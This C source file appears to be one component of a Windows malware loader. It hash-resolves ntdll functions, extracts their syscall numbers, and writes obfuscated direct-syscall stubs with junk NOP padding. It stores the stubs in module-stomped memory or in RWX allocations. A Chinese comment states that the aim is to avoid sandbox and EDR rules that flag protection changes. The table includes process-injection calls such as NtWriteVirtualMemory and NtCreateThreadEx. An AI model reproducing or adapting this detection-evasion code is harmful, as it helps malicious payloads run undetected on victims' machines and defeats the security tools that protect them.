#include "Syscalls.h"
#include "ApiLoader.h"
#include "ProcLoader.h"
#include "utils.h"
#include "Stomper.h"

#define SYSCALL_HASH_NTALLOCATEVIRTUALMEMORY  HASH_FUNC_NTALLOCATEVIRTUALMEMORY   /* 跟随 ApiDefines.h 的种子，换种子即一致 */
#define SYSCALL_HASH_NTWRITEVIRTUALMEMORY  HASH_FUNC_NTWRITEVIRTUALMEMORY   /* 跟随 ApiDefines.h 的种子，换种子即一致 */
#define SYSCALL_HASH_NTPROTECTVIRTUALMEMORY  HASH_FUNC_NTPROTECTVIRTUALMEMORY   /* 跟随 ApiDefines.h 的种子，换种子即一致 */
#define SYSCALL_HASH_NTCREATETHREADEX  HASH_FUNC_NTCREATETHREADEX   /* 跟随 ApiDefines.h 的种子，换种子即一致 */
#define SYSCALL_HASH_NTCREATESECTION  HASH_FUNC_NTCREATESECTION   /* 跟随 ApiDefines.h 的种子，换种子即一致 */
#define SYSCALL_HASH_NTMAPVIEWOFSECTION  HASH_FUNC_NTMAPVIEWOFSECTION   /* 跟随 ApiDefines.h 的种子，换种子即一致 */
#define SYSCALL_HASH_NTUNMAPVIEWOFSECTION  HASH_FUNC_NTUNMAPVIEWOFSECTION   /* 跟随 ApiDefines.h 的种子，换种子即一致 */
#define SYSCALL_HASH_NTWAITFORSINGLEOBJECT  HASH_FUNC_NTWAITFORSINGLEOBJECT   /* 跟随 ApiDefines.h 的种子，换种子即一致 */
#define SYSCALL_HASH_NTDELAYEXECUTION  HASH_FUNC_NTDELAYEXECUTION   /* 跟随 ApiDefines.h 的种子，换种子即一致 */
#define SYSCALL_HASH_NTQUERYVIRTUALMEMORY  HASH_FUNC_NTQUERYVIRTUALMEMORY   /* 跟随 ApiDefines.h 的种子，换种子即一致 */

SYSCALL_TABLE* g_Syscalls = NULL;

DWORD GetSyscallNumber(HMODULE hNtdll, PVOID pFunc)
{
	PBYTE pBytes = (PBYTE)pFunc;

	if (pBytes[0] == 0x4C && pBytes[1] == 0x8B && pBytes[2] == 0xD1
		&& pBytes[3] == 0xB8)
		return *(DWORD*)(pBytes + 4);

	if (pBytes[0] == 0xB8)
		return *(DWORD*)(pBytes + 1);

	return 0;
}

void BuildSyscallStub(BYTE* pStub, DWORD ssn, ULONG variant)
{
	if (variant & 1) {
		pStub[0]  = 0x4C;
		pStub[1]  = 0x8B;
		pStub[2]  = 0xD1;
	} else {
		pStub[0]  = 0x51;
		pStub[1]  = 0x41;
		pStub[2]  = 0x5A;
	}
	pStub[3]  = 0xB8;
	*(DWORD*)(pStub + 4) = ssn;
	pStub[8]  = 0x0F;
	pStub[9]  = 0x05;
	pStub[10] = 0xC3;
	pStub[11] = 0x87;  // xchg eax, eax (junk NOP)
	pStub[12] = 0xC0;
	pStub[13] = 0x90;  // NOP
	pStub[14] = 0x90;  // NOP
	pStub[15] = 0x90;  // NOP
}

static BOOL ResolveSyscallEntry(SYSCALL_ENTRY* entry, HMODULE hNtdll, ULONG hash)
{
	PVOID pFunc = GetSymbolAddress(hNtdll, hash);
	if (!pFunc)
		return FALSE;

	// Remember the direct export first: the stub is an optimisation, and callers
	// fall back to this pointer when the stub cannot be built.
	entry->pFunc = pFunc;

#if !defined(_WIN64)
	// BuildSyscallStub() emits x64 encodings (mov r10, rcx / syscall). The Makefile
	// also produces 32-bit objects from this file, so a stub here would jump into
	// x64 opcodes and crash; use the resolved ntdll export instead.
	(void)hNtdll;
	return FALSE;
#endif

	DWORD ssn = GetSyscallNumber(hNtdll, pFunc);
	if (ssn == 0)
		return FALSE;

	/* 关键：不要"先 RW 再改成 RX"。沙盒/EDR 有一条通用规则就是
	   "把非系统分配改成只读可执行"（实测被抓：protection=0x20 PAGE_EXECUTE_READ），
	   判为运行时代码生成。两条规避路径，按优先级：
	     ① 踩踏池（模块 .text 内部，StompInit 时一次性 RWX）——代码落在合法模块里，
	        既没有私有可执行分配，也没有保护属性变更；
	     ② 退化路径：直接 PAGE_EXECUTE_READWRITE 一次性分配，不产生"改保护"事件。
	   注意：这条路径不再调用 VirtualProtect，因此下面也不再要求它已解析
	   （否则会在解析失败的机器上静默禁用系统调用）。 */
	BYTE* stub = NULL;
#ifdef USE_MODULE_STOMPING
	stub = (BYTE*)StompAlloc(SYSCALL_STUB_SIZE);
#endif
	if (!stub) {
		stub = (BYTE*)ApiWin->VirtualAlloc(NULL, SYSCALL_STUB_SIZE,
			MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
	}
	if (!stub)
		return FALSE;

	BuildSyscallStub(stub, ssn, ssn & 3);

	entry->pSyscallStub = stub;
	entry->dwSSN        = ssn;

	return TRUE;
}

BOOL InitSyscalls()
{
	g_Syscalls = (SYSCALL_TABLE*)ApiWin->LocalAlloc(LPTR, sizeof(SYSCALL_TABLE));
	if (!g_Syscalls)
		return FALSE;

	HMODULE hNtdll = GetModuleAddress(HASH_LIB_NTDLL);
	if (!hNtdll)
		return FALSE;

	ResolveSyscallEntry(&g_Syscalls->ntAllocateVirtualMemory,  hNtdll, SYSCALL_HASH_NTALLOCATEVIRTUALMEMORY);
	ResolveSyscallEntry(&g_Syscalls->ntWriteVirtualMemory,      hNtdll, SYSCALL_HASH_NTWRITEVIRTUALMEMORY);
	ResolveSyscallEntry(&g_Syscalls->ntProtectVirtualMemory,    hNtdll, SYSCALL_HASH_NTPROTECTVIRTUALMEMORY);
	ResolveSyscallEntry(&g_Syscalls->ntCreateThreadEx,          hNtdll, SYSCALL_HASH_NTCREATETHREADEX);
	ResolveSyscallEntry(&g_Syscalls->ntOpenProcess,             hNtdll, HASH_FUNC_NTOPENPROCESS);
	ResolveSyscallEntry(&g_Syscalls->ntOpenProcessToken,        hNtdll, HASH_FUNC_NTOPENPROCESSTOKEN);
	ResolveSyscallEntry(&g_Syscalls->ntClose,                   hNtdll, HASH_FUNC_NTCLOSE);
	ResolveSyscallEntry(&g_Syscalls->ntQuerySystemInformation,  hNtdll, HASH_FUNC_NTQUERYSYSTEMINFORMATION);
	ResolveSyscallEntry(&g_Syscalls->ntQueryInformationProcess, hNtdll, HASH_FUNC_NTQUERYINFORMATIONPROCESS);
	ResolveSyscallEntry(&g_Syscalls->ntTerminateProcess,        hNtdll, HASH_FUNC_NTTERMINATEPROCESS);
	ResolveSyscallEntry(&g_Syscalls->ntTerminateThread,         hNtdll, HASH_FUNC_NTTERMINATETHREAD);
	ResolveSyscallEntry(&g_Syscalls->ntFreeVirtualMemory,       hNtdll, HASH_FUNC_NTFREEVIRTUALMEMORY);
	ResolveSyscallEntry(&g_Syscalls->ntCreateSection,           hNtdll, SYSCALL_HASH_NTCREATESECTION);
	ResolveSyscallEntry(&g_Syscalls->ntMapViewOfSection,        hNtdll, SYSCALL_HASH_NTMAPVIEWOFSECTION);
	ResolveSyscallEntry(&g_Syscalls->ntUnmapViewOfSection,      hNtdll, SYSCALL_HASH_NTUNMAPVIEWOFSECTION);
	ResolveSyscallEntry(&g_Syscalls->ntWaitForSingleObject,     hNtdll, SYSCALL_HASH_NTWAITFORSINGLEOBJECT);
	ResolveSyscallEntry(&g_Syscalls->ntDelayExecution,          hNtdll, SYSCALL_HASH_NTDELAYEXECUTION);
	ResolveSyscallEntry(&g_Syscalls->ntQueryVirtualMemory,      hNtdll, SYSCALL_HASH_NTQUERYVIRTUALMEMORY);

	return TRUE;
}
